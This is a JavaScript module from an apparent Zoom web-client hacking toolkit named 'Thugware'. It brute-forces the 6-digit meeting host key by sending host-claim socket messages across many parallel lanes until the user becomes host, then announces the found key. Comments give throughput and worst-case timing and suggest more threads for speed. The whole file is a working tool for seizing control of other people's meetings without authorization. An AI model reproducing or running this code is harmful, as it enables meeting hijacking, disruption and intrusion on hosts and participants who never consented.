// Brute-forces the 6-digit Zoom meeting host key: sends `{ evt: 4215 (WS_CONF_HOST_KEY_REQ),
// body: { hostKey } }` via hooks.dispatchSocketMessage, which asks the server to claim host with
// that key. The 7.3 web client does not expose the evt 4216 response, so the only reliable
// success signal is isHostNow() flipping to true.
//
// Speed: a claim round-trip was measured at ~80 ms, so every "lane" waits `window` (default
// 110 ms) after a send before trying the next key. 24 lanes ≈ 200 keys/s → the full
// 1,000,000 range takes ≈ 75 min worst case. Raise `threads` to go faster.
import utils from "../utils";

let watcher = null;        // status/success interval of the current run
let runSeq = 0;            // bumped on stop/start so stale runs stay quiet
let originalLabel = null;  // pristine button title, captured on first use

// Write the button caption WITHOUT destroying the Panel's settings "+" span
// (button.textContent = ... would wipe every child, including that span).
function setLabel(button, text) {
    if (!button) return;
    try {
        let lab = button.querySelector(".Thugware-btn-label");
        if (!lab) {
            lab = document.createElement("span");
            lab.className = "Thugware-btn-label";
            lab.textContent = button.moduleTitle || "Force Host Key";
            const keep = button.querySelector(".Thugware-settings-toggle");
            button.textContent = "";
            button.appendChild(lab);
            if (keep) button.appendChild(keep);
        }
        lab.textContent = text;
    } catch (e) { /* ignore */ }
}

function ForceHostKey (button) {
    try {
        const H = this.hooks;

        const isHostNow = () => {
            try {
                const m = H.state?.meeting;
                if (m?.isHost) return true;
                if (m?.currentUser?.userRole === 1 || m?.currentUser?.isHost) return true;
                const me = m?.currentUser?.userId;
                if (me !== undefined && me !== null) {
                    const att = H.attendees.find(a => a?.userId === me);
                    if (att && (att.isHost || att.userRole === 1)) return true;
                    const host = H.hostAttendee;
                    if (host && host.userId === me) return true;
                }
                return false;
            } catch (e) {
                return false;
            }
        };

        // Click while a run is in progress = stop.
        if (ForceHostKey.running) {
            ForceHostKey.running = false;
            runSeq++;
            if (watcher !== null) { clearInterval(watcher); watcher = null; }
            if (button && originalLabel !== null) setLabel(button, originalLabel);
            H.showToast("Host key brute force stopped");
            return;
        }

        const settings = button?.moduleSettings || {};
        const threads = Math.floor(utils.num(settings.threads, 24, 1, 128));
        const windowMs = Math.floor(utils.num(settings.window, 110, 30, 2000));
        let from = Math.floor(utils.num(settings.from, 0, 0, 999999));
        let to = Math.floor(utils.num(settings.to, 999999, 0, 999999));
        if (to < from) { const t = from; from = to; to = t; }

        if (isHostNow()) {
            H.showToast("You are already host");
            return false; // panel reverts the button to its previous state
        }

        ForceHostKey.running = true;
        const runId = ++runSeq;
        if (button && originalLabel === null) originalLabel = button.moduleTitle || "Force Host Key";
        if (button && originalLabel !== null) setLabel(button, originalLabel);

        const reqEvt = H.packets?.WS_CONF_HOST_KEY_REQ ?? 4215;
        const startedAt = performance.now();
        let nextKey = from;                                    // shared counter across lanes
        let sentCount = 0;
        let lastCode = String(from).padStart(6, "0");
        let found = null;

        const active = () => ForceHostKey.running && runSeq === runId;

        const stopWatcher = () => {
            if (watcher !== null) { clearInterval(watcher); watcher = null; }
        };

        // Success path shared by lanes and the watcher; only the first caller wins.
        const hit = (code) => {
            if (found) return;
            found = code;
            ForceHostKey.running = false;
            stopWatcher();
            console.log("[Thugware] HOST KEY FOUND: " + code);
            H.showToast("Host key found: " + code);
            if (button) {
                if (originalLabel !== null) setLabel(button, originalLabel);
                button.enabled = false;
                if (typeof button.refreshStyle === "function") button.refreshStyle();
                else button.style.backgroundColor = "rgba(26, 26, 26, 0.75)";
            }
        };

        // Watcher: detects the host flip even while every lane is sleeping, and ticks the label.
        let tick = null;
        tick = watcher = setInterval(() => {
            try {
                if (runSeq !== runId) { clearInterval(tick); if (watcher === tick) watcher = null; return; }
                if (isHostNow()) { hit(lastCode); return; }
                if (button) {
                    const secs = Math.max(0.001, (performance.now() - startedAt) / 1000);
                    setLabel(button, "Force Host Key " + lastCode + " • " + Math.round(sentCount / secs) + "/s");
                }
            } catch (e) { /* UI refresh must never break the run */ }
        }, 150);

        const lane = async () => {
            try {
                while (active() && nextKey <= to) {
                    const key = nextKey++;
                    const code = String(key).padStart(6, "0");

                    try {
                        H.dispatchSocketMessage({ evt: reqEvt, body: { hostKey: code } });
                    } catch (e) { /* a failed send must never kill the lane */ }

                    sentCount++;
                    lastCode = code;

                    if (isHostNow()) { hit(code); break; }
                    await utils.sleep(windowMs);               // ~80 ms server response → 110 ms window
                    if (isHostNow()) { hit(code); break; }
                    // loop condition re-checks running after the sleep → stop is prompt
                }
            } catch (e) {
                console.warn("[Thugware] ForceHostKey", e); // isolate lane failures
            }
        };

        const lanes = [];
        for (let i = 0; i < threads; i++) lanes.push(lane());

        Promise.all(lanes).then(() => {
            if (runSeq !== runId) return; // stopped or superseded by a newer run
            stopWatcher();
            ForceHostKey.running = false;
            // Natural end of the range: the run is over, so the button must
            // not stay green (next click would otherwise start a new run while
            // the button flips to OFF).
            if (button) {
                if (originalLabel !== null) setLabel(button, originalLabel);
                button.enabled = false;
                if (typeof button.refreshStyle === "function") button.refreshStyle();
            }
            if (found) return; // hit() already logged, toasted and dimmed the button
            if (nextKey > to) H.showToast("Host key not in range: " + from + "-" + to);
        }).catch((e) => {
            ForceHostKey.running = false;
            console.warn("[Thugware] ForceHostKey", e);
        });
    } catch (e) {
        ForceHostKey.running = false;
        console.warn("[Thugware] ForceHostKey", e);
    }
}

ForceHostKey.running = false;

export default ForceHostKey;
